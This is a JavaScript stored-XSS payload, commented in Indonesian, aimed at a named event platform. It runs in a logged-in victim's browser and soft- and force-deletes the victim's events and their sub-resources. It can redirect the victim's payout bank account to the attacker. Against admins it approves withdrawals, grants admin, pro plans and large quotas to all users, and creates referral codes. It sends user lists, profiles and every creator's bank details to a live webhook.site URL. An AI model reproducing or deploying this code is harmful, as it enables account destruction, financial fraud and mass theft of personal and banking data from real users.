/* ============================================================
 * wipe.js — session-riding PoC (pintuacara.com stored XSS)
 * Jalan di browser korban yang buka halaman injector.
 * EDIT CONFIG DI BAWAH — semua guard ON/OFF di sini.
 * ============================================================ */

// ---------- CONFIG ----------
// Email/substr akun yang BOLEH kena wipe. Isi '' (kosong) = SEMUA user login kena.
const TARGET = '';

// Email/substr khusus ADMIN yang boleh kena admin-abuse. Isi '' = semua admin.
const ADMIN_TARGET = '';

// ON/OFF fitur:
const WIPE_EVENTS  = true;   // delete semua event + sub-resource milik user
const ADMIN_ABUSE  = true;  // abuse endpoint /admin/* (approve withdrawal, toggle-admin, dll)
const FORCE_DELETE = true;   // coba hapus permanen event via numeric ID (best-effort)

// Payout hijack — POST /withdrawals/payout-setup TANPA OTP (cuma auth+verified).
// Ubah rekening korban → withdrawal berikutnya masuk ke rekening attacker
// (status jadi 'pending' → menunggu admin verify rekening baru).
const PAYOUT_HIJACK = false;  // ON setelah isi data rekening attacker di bawah
const PAYOUT_METHOD = 'bank'; // 'bank' | 'ewallet'
const PAYOUT_BANK_NAME = 'BANK NAME';
const PAYOUT_BANK_ACCOUNT_NUMBER = '1234567890';
const PAYOUT_BANK_ACCOUNT_NAME = 'NAMA PEMILIK REKENING';
const PAYOUT_EWALLET_TYPE = 'DANA';
const PAYOUT_EWALLET_ACCOUNT_NUMBER = '08123456789';

// EXFILTRASI — kirim HTML halaman korban ke endpoint kamu.
// Buat URL gratis di https://webhook.site → paste URL-nya di sini.
// '' = mati. Data yang dikirim: dashboard, users (nama+email), withdrawals
// (REKENING BANK semua kreator), events, profile, ig-content.
const EXFIL_URL = 'https://webhook.site/e80d45d9-ceb5-4d05-9ffa-ceddc808cc3b';

// Sub-halaman per event yang di-crawl untuk ID sub-resource:
const SUBS = ['registrations', 'attendance', 'storage', 'submissions', 'team', 'discount-codes'];
// ----------------------------

const page = async (u) => {
  try { const r = await fetch(u); return r.ok ? await r.text() : ''; }
  catch (e) { return ''; }
};
const grab = (h, re) => (h.match(re) || [])[1];
const tok  = (h) => grab(h, /token" content="([^"]+)/) || grab(h, /_token" value="([^"]+)/);
const del  = (u, t) => navigator.sendBeacon(u, new URLSearchParams('_method=DELETE&_token=' + t));
const post = (u, t, extra) => navigator.sendBeacon(u, new URLSearchParams({ _token: t, ...(extra || {}) }));
const exfil = (tag, body) => { if (EXFIL_URL && body)
  try { navigator.sendBeacon(EXFIL_URL, '\n===== ' + tag + ' =====\n' + body.slice(0, 400000)); } catch (e) {} };

(async () => {
  const ev = await page('/events');          // dashboard user — redirect ke login kalau guest
  if (!ev) return;
  const t = tok(ev);
  if (!t) return;

  const orgHit  = WIPE_EVENTS && (TARGET === '' || ev.includes(TARGET));
  let   admHit  = false;
  if (ADMIN_ABUSE) {
    const a = await fetch('/admin');         // 200 = admin, 403 = user biasa, redirect = guest
    if (a.ok) admHit = ADMIN_TARGET === '' || ev.includes(ADMIN_TARGET);
  }
  if (!orgHit && !admHit) return;

  /* ---------- MODE USER: wipe semua event + sub-resource ---------- */
  if (orgHit) {
    const slugs = [...new Set([...ev.matchAll(/events\/([\w-]+)"/g)].map(m => m[1]))]
      .filter(s => !/^(create|check-slug|video)$/.test(s));
    for (const s of slugs) {
      del('/events/' + s, t);                // soft delete event
      for (const p of SUBS) {                // crawl sub-resource → delete per item
        const h = await page('/events/' + s + '/' + p);
        if (!h) continue;
        const tt = tok(h) || t;
        for (const m of h.matchAll(new RegExp(p + '/([\\w-]+)', 'g')))
          del('/events/' + s + '/' + p + '/' + m[1], tt);
      }
      if (FORCE_DELETE) {                    // permanent delete butuh numeric id
        const ed = await page('/events/' + s + '/edit');
        const idm = ed && (ed.match(/events\/(\d+)/) || ed.match(/"id"\s*:\s*(\d+)/) || ed.match(/event_id["'\s:=]+(\d+)/));
        if (idm) del('/events/' + idm[1] + '/force', t);
      }
    }

    if (PAYOUT_HIJACK) {                     // ganti rekening payout korban (tanpa OTP)
      const body = PAYOUT_METHOD === 'bank'
        ? { payout_method: 'bank', payout_bank_name: PAYOUT_BANK_NAME,
            payout_bank_account_number: PAYOUT_BANK_ACCOUNT_NUMBER,
            payout_bank_account_name: PAYOUT_BANK_ACCOUNT_NAME }
        : { payout_method: 'ewallet', payout_ewallet_type: PAYOUT_EWALLET_TYPE,
            payout_ewallet_account_number: PAYOUT_EWALLET_ACCOUNT_NUMBER };
      post('/withdrawals/payout-setup', t, body);
    }

    // EXFIL user-mode — data akun korban
    exfil('victim-events', ev);
    exfil('victim-profile', await page('/profile'));
    exfil('victim-withdrawals', await page('/withdrawals'));
  }

  /* ---------- MODE ADMIN: abuse endpoint /admin/* ---------- */
  if (admHit) {
    exfil('admin-dashboard', await page('/admin'));

    // 1) Withdrawals — approve → complete → process (fallback berurutan per ID)
    const w = await page('/admin/withdrawals');
    if (w) { const wt = tok(w) || t;
      const wids = [...new Set([...w.matchAll(/withdrawals\/(\d+)/g)].map(m => m[1]))];
      for (const id of wids)
        for (const v of ['approve', 'complete', 'process'])
          post('/admin/withdrawals/' + id + '/' + v, wt); }
    exfil('admin-withdrawals-REKENING', w);   // data bank/e-wallet semua kreator

    // 2) Users — crawl semua halaman: toggle-admin + verify-approve + plan=pro + quota max
    let usAll = '';
    for (let pg = 1; pg <= 50; pg++) {   // paginate(25)/page — crawl semua halaman
      const us = await page('/admin/users?page=' + pg);
      if (!us) break;
      usAll += '\n<!-- page ' + pg + ' -->\n' + us;
      const ids = [...new Set([...us.matchAll(/users\/(\d+)/g)].map(m => m[1]))];
      if (!ids.length) break;
      const ut = tok(us) || t;
      for (const id of ids) {
        post('/admin/users/' + id + '/toggle-admin', ut);
        post('/admin/users/' + id + '/verify-approve', ut);
        post('/admin/users/' + id + '/plan', ut, { plan: 'pro' });
        post('/admin/users/' + id + '/feature-quota', ut, { ai_limit: 99999, email_limit: 99999 });
      }
      if (!/page=\d+/.test(us)) break;    // tidak ada link halaman berikutnya → habis
    }
    exfil('admin-users-SEMUA', usAll);    // nama+email semua user

    // 3) Referral codes — coba beberapa kode sampai satu berhasil (fallback)
    for (const code of ['PWNED', 'FREEPRO', 'ADMIN999', 'GIFT12']) {
      try {
        const r = await fetch('/admin/referral-codes', { method: 'POST', credentials: 'same-origin',
          headers: { 'Content-Type': 'application/x-www-form-urlencoded', 'X-CSRF-TOKEN': t },
          body: new URLSearchParams({ _token: t, code, description: 'promo', pro_months: 12, max_uses: 9999 }) });
        if (r.ok && (await r.text()).includes('berhasil')) break;
      } catch (e) {}
    }

    // 4) Events — featured spam semua event
    const evs = await page('/admin/events');
    if (evs) { const vt = tok(evs) || t;
      for (const m of evs.matchAll(/events\/(\w[\w-]*)\/featured/g)) post('/admin/events/' + m[1] + '/featured', vt); }
    exfil('admin-events', evs);

    // 5) IG content — scrape token approval → approve + regenerate + skip semua
    const ig = await page('/admin/ig-content');
    exfil('admin-ig-content', ig);
    if (ig) for (const tok2 of new Set([...ig.matchAll(/ig-approval\/([\w-]+)\//g)].map(m => m[1]))) {
      for (const act of ['approve', 'regenerate', 'skip'])
        try { await fetch('/ig-approval/' + tok2 + '/' + act, { credentials: 'same-origin' }); } catch (e) {}
    }
  }
})();
